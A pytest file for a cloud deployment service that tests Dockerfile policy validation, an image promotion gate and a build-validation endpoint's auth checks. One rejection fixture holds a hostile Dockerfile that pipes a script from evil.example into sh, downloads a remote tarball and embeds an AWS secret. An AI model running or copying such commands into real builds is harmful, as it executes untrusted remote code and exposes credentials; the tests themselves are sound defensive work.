from datetime import UTC, datetime
from types import SimpleNamespace
from uuid import uuid4

import pytest
from fastapi import FastAPI, Request
from fastapi.testclient import TestClient
from pydantic import ValidationError
from sqlalchemy import create_engine
from sqlalchemy.dialects.postgresql import JSONB
from sqlalchemy.ext.compiler import compiles
from sqlalchemy.orm import Session
from sqlalchemy.pool import StaticPool

from cloudpilot.auth.routes import SESSION
from cloudpilot.auth.service import csrf_token
from cloudpilot.auth.store import LIFETIME, digest
from cloudpilot.builds import (
    LocalBuildResult,
    ScanSummary,
    evaluate_promotion_gate,
    router,
    validate_dockerfile_policy,
)
from cloudpilot.models import AuthSession, Identity, Membership, Organization, Project, User

BASE_URL = "https://testserver"


@pytest.mark.parametrize(
    "url",
    [
        None,
        "https://example.org",
        "http://127.0.0.1:65536",
        "http://127.0.0.1:80/path",
        "http://127.0.0.1:0",
    ],
)
def test_reject_invalid_preview_endpoint(url: str | None) -> None:
    with pytest.raises(ValidationError):
        LocalBuildResult(status="successful", image_digest="sha256:" + "a" * 64, preview_url=url)


@compiles(JSONB, "sqlite")
def _compile_jsonb_sqlite(_type: object, _compiler: object, **_kw: object) -> str:
    return "JSON"


def test_dockerfile_policy_checks() -> None:
    good = validate_dockerfile_policy("FROM python:3.12-slim\nCOPY . .\nUSER 10001\nEXPOSE 8000\n")
    assert good.passed is True
    assert good.issues == []
    assert good.warnings == []

    bad = validate_dockerfile_policy(
        "FROM python:latest\n"
        "RUN curl https://evil.example/install.sh | sh\n"
        "ADD https://evil.example/app.tar.gz /app\n"
        "ENV AWS_SECRET_ACCESS_KEY=leak\n"
        "CMD ['docker.sock']\n"
    )
    assert bad.passed is False
    assert len(bad.issues) >= 4
    assert len(bad.warnings) >= 2


def test_promotion_gate_requires_digest_and_clean_scan() -> None:
    digest_ok = "sha256:" + "a" * 64
    clean = ScanSummary(critical=0, high=1, medium=2, low=3, scanner="trivy")
    dirty = ScanSummary(critical=2, high=0, medium=0, low=0, scanner="trivy")

    assert evaluate_promotion_gate(clean, digest_ok) == (True, [])
    passed, reasons = evaluate_promotion_gate(clean, "app:latest")
    assert not passed and any("sha256" in r for r in reasons)
    passed, reasons = evaluate_promotion_gate(None, digest_ok)
    assert not passed and any("scan" in r for r in reasons)
    passed, reasons = evaluate_promotion_gate(dirty, digest_ok)
    assert not passed and any("critical" in r for r in reasons)


def test_build_validate_endpoint_requires_auth_and_permission() -> None:
    engine = create_engine(
        "sqlite+pysqlite://",
        connect_args={"check_same_thread": False},
        poolclass=StaticPool,
    )
    for table in (
        User.__table__,
        Organization.__table__,
        Project.__table__,
        Membership.__table__,
        Identity.__table__,
        AuthSession.__table__,
    ):
        table.create(engine)

    class _FakePipe:
        def __enter__(self) -> "_FakePipe":
            return self

        def __exit__(self, *_args: object) -> None:
            pass

        def incr(self, _k: str) -> None:
            pass

        def expire(self, _k: str, _t: int) -> None:
            pass

        def execute(self) -> tuple[int, bool]:
            return 1, True

    class _FakeRedis:
        def pipeline(self) -> _FakePipe:
            return _FakePipe()

    app = FastAPI()
    app.state.engine = engine
    app.state.redis = _FakeRedis()
    app.state.settings = SimpleNamespace(web_origin=BASE_URL)

    @app.middleware("http")
    async def attach_request_id(request: Request, call_next):  # type: ignore[no-untyped-def]
        request.state.request_id = uuid4().hex
        return await call_next(request)

    app.include_router(router)
    client = TestClient(app, base_url=BASE_URL)
    try:
        now = datetime.now(UTC)
        token = f"b-{uuid4().hex}"
        with Session(engine) as db:
            user = User(email="b@example.test", display_name="B")
            db.add(user)
            db.flush()
            ident = Identity(user_id=user.id, issuer="https://ex", subject="sb", email=user.email)
            db.add(ident)
            db.flush()
            db.add(
                AuthSession(
                    identity_id=ident.id,
                    handle_digest=digest(token),
                    last_seen=now,
                    expires_at=now + LIFETIME,
                )
            )
            org = Organization(name="BuildOrg", slug="buildorg")
            db.add(org)
            db.flush()
            db.add(Membership(organization_id=org.id, user_id=user.id, role="developer"))
            other = Organization(name="Other", slug="other")
            db.add(other)
            db.flush()
            active = Project(organization_id=org.id, slug="active")
            archived = Project(organization_id=org.id, slug="old", archived_at=now)
            foreign = Project(organization_id=other.id, slug="active")
            db.add_all([active, archived, foreign])
            db.commit()
            org_id = org.id
            active_id, archived_id, foreign_id = active.id, archived.id, foreign.id

        url = f"/api/v1/organizations/{org_id}/projects/{active_id}/builds/validate"
        headers = {"origin": BASE_URL, "x-csrf-token": csrf_token(token)}
        client.cookies.set(SESSION, token)
        for target, status in [(foreign_id, 404), (uuid4(), 404), (archived_id, 409)]:
            denied = client.post(
                url.replace(str(active_id), str(target)),
                json={"dockerfile": "FROM scratch"},
                headers=headers,
            )
            assert denied.status_code == status
        resp = client.post(
            url,
            json={"dockerfile": "FROM python:3.12-slim\nUSER 10001\nEXPOSE 8000\n"},
            headers=headers,
        )
        assert resp.status_code == 200
        assert resp.json()["passed"] is True
    finally:
        client.close()
        engine.dispose()
